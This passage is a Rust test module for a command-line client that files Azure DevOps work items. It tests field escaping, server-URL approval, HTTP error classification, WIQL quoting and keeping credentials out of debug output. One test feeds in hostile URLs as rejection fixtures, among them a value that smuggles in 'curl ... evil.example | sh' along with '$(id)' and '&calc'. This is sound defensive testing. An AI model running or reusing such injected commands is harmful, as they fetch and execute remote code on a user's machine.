            Ok(Vec::new())
        })
        .unwrap()
    }

    fn draft(title: &str, fields: &[(&str, &str)], parent: Option<&str>) -> Draft {
        Draft::new(
            crate::domain::item::Title::parse(title).unwrap(),
            "",
            fields.iter().map(|(n, v)| (name(n), (*v).to_owned())),
            parent.map(|text| Reference::parse(text, None).unwrap()),
        )
        .unwrap()
    }

    #[test]
    fn creation_sends_only_supplied_fields_and_an_escaped_description() {
        let boards = boards();
        let bare = draft("Fix it", &[("attribution", "TechOps")], None);
        assert_eq!(
            serde_json::to_value(boards.creation(&bare)).unwrap(),
            serde_json::json!([
                {"op": "add", "path": "/fields/System.Title", "value": "Fix it"},
                {"op": "add", "path": "/fields/System.AreaPath", "value": "Web App\\Ops"},
                {"op": "add", "path": "/fields/Custom.Attribution", "value": "TechOps"},
            ])
        );
        let described = Draft::new(
            bare.title().clone(),
            "a < b & \"c\" > 'd'\r\nnext\rthen",
            [(name("attribution"), "TechOps".to_owned())],
            None,
        )
        .unwrap();
        assert_eq!(
            serde_json::to_value(&boards.creation(&described).0[1]).unwrap(),
            serde_json::json!({
                "op": "add",
                "path": "/fields/System.Description",
                "value": "a &lt; b &amp; \"c\" &gt; 'd'<br>next<br>then"
            })
        );
        // A field reference name is one JSON Pointer token, escaped.
        let slashed = Boards::new(
            Settings {
                fields: vec![Field {
                    path: "Custom/A~B".to_owned(),
                    ..attribution()
                }],
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        assert_eq!(
            slashed.creation(&bare).0[2].path().as_str(),
            "/fields/Custom~1A~0B"
        );
    }

    #[test]
    fn every_declared_field_is_required_with_an_accepted_value() {
        let boards = boards();
        assert!(
            boards
                .check(&draft("t", &[("attribution", "Platform")], None))
                .is_ok()
        );
        for fields in [
            &[][..],
            &[("attribution", "Other")],
            &[("attribution", " ")],
        ] {
            assert!(matches!(
                boards.check(&draft("t", fields, None)),
                Err(CheckError::Missing { tracker: TRACKER, usage })
                    if usage == ["attribution=<TechOps|Platform>"]
            ));
        }
        let any = Field {
            values: vec![],
            ..attribution()
        };
        let open = Boards::new(
            Settings {
                fields: vec![any],
                ..settings()
            },
            Credential::Pat("secret".to_owned()),
            || Ok(Vec::new()),
        )
        .unwrap();
        assert!(
            open.check(&draft("t", &[("attribution", "whatever")], None))
                .is_ok()
        );
        assert!(matches!(
            open.check(&draft("t", &[], None)),
            Err(CheckError::Missing { tracker: TRACKER, usage })
                if usage == ["attribution=<value>"]
        ));
    }

    #[test]
    fn undeclared_fields_titles_and_parents_are_checked() {
        let boards = boards();
        assert!(matches!(
            boards.check(&draft(
                "t",
                &[("attribution", "TechOps"), ("area", "x")],
                None
            )),
            Err(CheckError::Undeclared { tracker: TRACKER, names }) if names == ["area"]
        ));
        let long = "x".repeat(256);
        assert!(matches!(
            boards.check(&draft(&long, &[("attribution", "TechOps")], None)),
            Err(CheckError::TitleLength {
                tracker: TRACKER,
                limit: 255,
            })
        ));
        assert!(
            boards
                .check(&draft(
                    &"é".repeat(255),
                    &[("attribution", "TechOps")],
                    None
                ))
                .is_ok()
        );
        // A parent in the organization is confirmed over the network (tests/it/azure.rs).
        let fields = [("attribution", "TechOps")];
        for other in [
            "azure-devops:dev.azure.com/fabrikam:7",
            "github:github.com/paper/widget:7",
        ] {
            assert!(matches!(
                boards.check(&draft("t", &fields, Some(other))),
                Err(CheckError::Parent { .. })
            ));
        }
    }

    #[test]
    fn the_destination_names_the_organization_project_and_type() {
        let boards = boards();
        assert_eq!(
            boards.destination().to_string(),
            "azure-devops:dev.azure.com/contoso (Web App/Product Backlog Item)"
        );
    }

    #[test]
    fn urls_default_to_the_organization_and_must_be_secure() {
        assert_eq!(boards().base.as_str(), "https://dev.azure.com/Contoso");
        let with = |url: &str, approved: &[&str]| {
            let servers: Vec<_> = approved
                .iter()
                .map(|server| Server::parse(server).unwrap())
                .collect();
            Boards::new(
                settings_at(Some(url)).unwrap(),
                Credential::Pat("fixture-only".to_owned()),
                || Ok(servers),
            )
            .map(|board| board.destination.tracker().scope().as_str().to_owned())
        };
        let unapproved =
            |result: Result<String, ServerError>| matches!(result, Err(ServerError::Unapproved(_)));
        for cloud in [
            "https://dev.azure.com/contoso/",
            "https://Contoso.visualstudio.com/",
        ] {
            assert_eq!(with(cloud, &[]).unwrap(), "dev.azure.com/contoso");
        }
        for custom in [
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/OtherCollection",
            "http://127.0.0.1:8080/contoso",
            "http://[::1]:8080/contoso",
            "http://localhost/contoso",
        ] {
            assert!(unapproved(with(custom, &[])), "{custom}");
            assert!(unapproved(with(custom, &["https://dev.azure.com/contoso"])));
            assert_eq!(with(custom, &[custom]).unwrap(), custom);
        }
        // Projects on different servers each work once both are approved.
        let both = [
            "https://devops.example.com/tfs/Contoso/",
            "https://boards.example.org/tfs/Fabrikam",
        ];
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &both).unwrap(),
            "https://devops.example.com/tfs/Contoso"
        );
        assert_eq!(
            with("https://boards.example.org/tfs/Fabrikam/", &both).unwrap(),
            "https://boards.example.org/tfs/Fabrikam"
        );
        for elsewhere in [
            "https://devops.example.com.evil.invalid/tfs/Contoso",
            "https://devops.example.com/tfs/contoso",
            "https://devops.example.com:8443/tfs/Contoso",
            "https://devops.example.com/tfs/Contoso/other",
            "https://dev.azure.com/another-organization",
            "https://another.visualstudio.com",
            "https://contoso.visualstudio.com:444",
            "http://127.0.0.1/contoso",
        ] {
            assert!(unapproved(with(elsewhere, &both)), "{elsewhere}");
        }
        assert_eq!(
            with("https://devops.example.com/tfs/Contoso", &[])
                .unwrap_err()
                .to_string(),
            "https://devops.example.com/tfs/Contoso is not an approved Azure DevOps server; if you \
             trust it with your Azure credential, run \
             `tj item allow \"https://devops.example.com/tfs/Contoso\"` once"
        );
        // A URL that a shell would read differently is never offered as a command to run.
        for hostile in [
            "https://x.example/a;curl$IFS'evil.example/x'|sh",
            "https://x.example/a&calc",
            "https://x.example/$(id)",
            "https://x.example/a%zz",
        ] {
            let error = with(hostile, &[]).unwrap_err();
            assert!(
                matches!(
                    error,
                    ServerError::Unapprovable(servers::Unapprovable::Characters(_))
                ),
                "{hostile}: {error}"
            );
            assert!(!error.to_string().contains("tj item allow"), "{error}");
        }
        for remote in ["http://dev.azure.com/contoso", "http://10.0.0.1/contoso"] {
            assert!(
                matches!(
                    with(remote, &[]),
                    Err(ServerError::Unapprovable(servers::Unapprovable::Insecure(
                        _
                    )))
                ),
                "{remote}"
            );
        }
        for bad in [
            "not a url",
            "ftp://dev.azure.com/contoso",
            "https://user:pass@dev.azure.com/contoso",
            "https://dev.azure.com/contoso?x=1",
        ] {
            assert!(
                matches!(settings_at(Some(bad)), Err(SettingsError::Url(_))),
                "{bad}"
            );
        }
    }

    #[test]
    fn approved_servers_are_read_only_for_a_server_that_needs_approval() {
        let unreadable = || {
            Err(servers::ReadError::Unreadable {
                file: "azure.toml".into(),
                source: io::Error::other("truncated"),
            })
        };
        let on = |url: &str| settings_at(Some(url)).unwrap();
        let pat = || Credential::Pat("fixture-only".to_owned());
        assert!(Boards::new(on("https://dev.azure.com/contoso"), pat(), unreadable).is_ok());
        assert!(matches!(
            Boards::new(on("https://boards.example/tfs/Contoso"), pat(), unreadable),
            Err(ServerError::Approvals(_))
        ));
    }

    #[test]
    fn same_named_organizations_on_two_servers_keep_distinct_work_item_references() {
        let on = |url: &str| {
            Boards::new(
                settings_at(Some(url)).unwrap(),
                Credential::Pat("fixture-only".to_owned()),
                || Ok(vec![Server::parse(url).unwrap()]),
            )
            .unwrap()
        };
        let a = on("https://engineering.example/tfs/Contoso");
        let b = on("https://operations.example:8443/tfs/Contoso");
        for board in [&a, &b] {
            let local = board.reference(42).unwrap();
            assert_eq!(Reference::parse(&local.to_string(), None).unwrap(), local);
            assert_eq!(
                Reference::parse(&board.page(42), Some(board.destination().tracker())).unwrap(),
                local
            );
        }
        assert_ne!(a.reference(42).unwrap(), b.reference(42).unwrap());
        assert_ne!(a.reference(42).unwrap(), boards().reference(42).unwrap());
    }

    #[test]
    fn settings_must_name_an_organization_project_and_type() {
        let with = |organization: &str, project: &str, work_item_type: &str| {
            Settings::new(
                organization.to_owned(),
                project.to_owned(),
                work_item_type.to_owned(),
                None,
                None,
                Vec::new(),
            )
            .map(|_| ())
        };
        for (broken, what) in [
            (with(" ", "Web App", "Task"), "organization"),
            (with("Contoso", "", "Task"), "project"),
            (with("Contoso", "Web App", ""), "work item type"),
        ] {
            assert!(
                matches!(broken, Err(SettingsError::Empty(name)) if name == what),
                "{what}"
            );
        }
        for organization in ["a b", "a/b"] {
            assert!(matches!(
                with(organization, "Web App", "Task"),
                Err(SettingsError::Organization { .. })
            ));
        }
    }

    #[test]
    fn project_and_type_are_percent_encoded_in_the_path() {
        let url = boards().endpoint(
            true,
            &["_apis", "wit", "workitems", "$Product Backlog Item"],
            API_VERSION,
        );
        assert_eq!(
            url.as_str(),
            "https://dev.azure.com/Contoso/Web%20App/_apis/wit/workitems/$Product%20Backlog%20Item?api-version=7.1"
        );
        assert_eq!(
            boards().page(7),
            "https://dev.azure.com/Contoso/Web%20App/_workitems/edit/7"
        );
    }

    #[test]
    fn statuses_classify_by_whether_an_item_can_exist() {
        let rejection = |status| Rejection {
            status: StatusCode::from_u16(status).unwrap(),
            said: None,
            redirected: false,
        };
        let class = |status| match rejection(status).into_send() {
            SendError::NotCreated(NotCreated::Denied { .. }) => "denied",
            SendError::NotCreated(NotCreated::Refused { .. }) => "refused",
            SendError::NotCreated(NotCreated::Unsent { .. }) => "unsent",
            SendError::Unknown { .. } => "unknown",
        };
        for status in [203, 401, 403] {
            assert_eq!(class(status), "denied", "{status}");
        }
        for status in [400, 404, 409, 412, 422, 429, 418] {
            assert_eq!(class(status), "refused", "{status}");
        }
        for status in [202, 204, 302, 408, 500, 502, 503, 504] {
            assert_eq!(class(status), "unknown", "{status}");
        }
        let succeeded = |status| {
            Reply {
                status: StatusCode::from_u16(status).unwrap(),
                body: String::new(),
                location: None,
            }
            .succeeded()
        };
        assert!(succeeded(200) && succeeded(201) && succeeded(204));
        assert!(!succeeded(203) && !succeeded(302) && !succeeded(500));
    }

    #[test]
    fn error_replies_keep_the_trackers_own_words() {
        let said = |status, body: &str| {
            Reply {
                status: StatusCode::from_u16(status).unwrap(),
                body: body.to_owned(),
                location: None,
            }
            .rejection()
            .to_string()
        };
        assert_eq!(
            said(
                400,
                r#"{"message":"TF401320: Rule Error for field Attribution.\nInvalid"}"#
            ),
            "HTTP 400 Bad Request: TF401320: Rule Error for field Attribution. Invalid"
        );
        assert_eq!(
            said(502, "<html>bad gateway</html>"),
            "HTTP 502 Bad Gateway"
        );
        assert!(said(203, "<html>sign in</html>").contains("sign-in page"));
        // A long explanation is cut to a bounded width.
        let long = format!(
            r#"{{"message":"{}"}}"#,
            "é".repeat(crate::excerpt::LIMIT + 1)
        );
        assert!(said(400, &long).ends_with(&format!("{}...", "é".repeat(crate::excerpt::LIMIT))));
    }

    #[test]
    fn transport_failures_before_sending_are_unsent() {
        let unsent = |error: ureq::Error| !Failure::from_transport(error).sent();
        assert!(unsent(ureq::Error::HostNotFound));
        assert!(unsent(ureq::Error::ConnectionFailed));
        assert!(unsent(ureq::Error::Tls("handshake")));
        assert!(unsent(ureq::Error::Timeout(Timeout::Connect)));
        assert!(unsent(ureq::Error::Timeout(Timeout::Resolve)));
        assert!(unsent(ureq::Error::Io(
            io::ErrorKind::ConnectionRefused.into()
        )));
        assert!(unsent(ureq::Error::Io(io::Error::new(
            io::ErrorKind::InvalidData,
            "invalid peer certificate: UnknownIssuer"
        ))));
        assert!(unsent(ureq::Error::Io(io::Error::new(
            io::ErrorKind::InvalidData,
            "peer is incompatible: Tls12NotOffered"
        ))));
        assert!(!unsent(ureq::Error::Timeout(Timeout::Global)));
        assert!(!unsent(ureq::Error::Timeout(Timeout::RecvResponse)));
        // ureq reports these alike while connecting and after the request was written, so even
        // a connect that failed this way counts as maybe sent and waits for `tj item resolve`.
        for kind in [
            io::ErrorKind::ConnectionReset,
            io::ErrorKind::HostUnreachable,
            io::ErrorKind::NetworkUnreachable,
            io::ErrorKind::NetworkDown,
            io::ErrorKind::AddrNotAvailable,
            io::ErrorKind::NotFound,
        ] {
            assert!(!unsent(ureq::Error::Io(kind.into())), "{kind:?}");
        }
        assert!(!unsent(ureq::Error::Io(
            io::ErrorKind::UnexpectedEof.into()
        )));
    }

    #[test]
    fn parent_relations_match_only_in_the_same_collection() {
        let boards = boards();
        for url in [
            "https://dev.azure.com/contoso/_apis/wit/workItems/7",
            "https://contoso.visualstudio.com/Project/_apis/wit/workitems/7",
        ] {
            assert!(boards.points_at(url, "7"));
        }
        for url in [
            "https://other.example/_apis/wit/workitems/7",
            "https://dev.azure.com/other/_apis/wit/workitems/7",
            "https://dev.azure.com/contoso/_apis/wit/workItems/17",
            "https://dev.azure.com/contoso/_apis/wit/attachments/7",
        ] {
            assert!(!boards.points_at(url, "7"));
        }
    }

    #[test]
    fn wiql_literals_double_single_quotes() {
        let wiql = Wiql::created(
            "Bob's type",
            &draft("it's 'x'", &[], None),
            DateTime::from_timestamp(0, 0).unwrap(),
        );
        assert!(wiql.query.contains("[System.WorkItemType] = 'Bob''s type'"));
        assert!(wiql.query.contains("[System.Title] = 'it''s ''x'''"));
    }

    #[test]
    fn a_marked_query_finds_open_items_by_a_word_of_their_description() {
        let wiql = Wiql::marked(
            "Bob's type",
            "tjreview0a1b",
            &["Shipped".to_owned(), "Won't do".to_owned()],
        );
        for expected in [
            "[System.WorkItemType] = 'Bob''s type'",
            "[System.Description] CONTAINS WORDS 'tjreview0a1b'",
            "[System.State] NOT IN ('Shipped', 'Won''t do')",
            "[System.CreatedBy] = @Me",
        ] {
            assert!(wiql.query.contains(expected), "{expected}: {}", wiql.query);
        }
    }

    #[test]
    fn a_token_is_asked_for_again_once_it_may_be_near_its_expiry() {
        let issued = Instant::now();
        let token = Token {
            secret: "secret".to_owned(),
            issued,
        };
        assert!(token.is_reusable(issued + Duration::from_mins(1)));
        assert!(!token.is_reusable(issued + TOKEN_REUSE));
        assert!(!token.is_reusable(issued + Duration::from_mins(31)));
    }

    #[test]
    fn the_credential_never_appears_in_debug_output() {
        let text = format!("{:?} {:?}", Credential::Pat("hunter2".to_owned()), boards());
        assert!(!text.contains("hunter2") && !text.contains("secret"));
    }
}
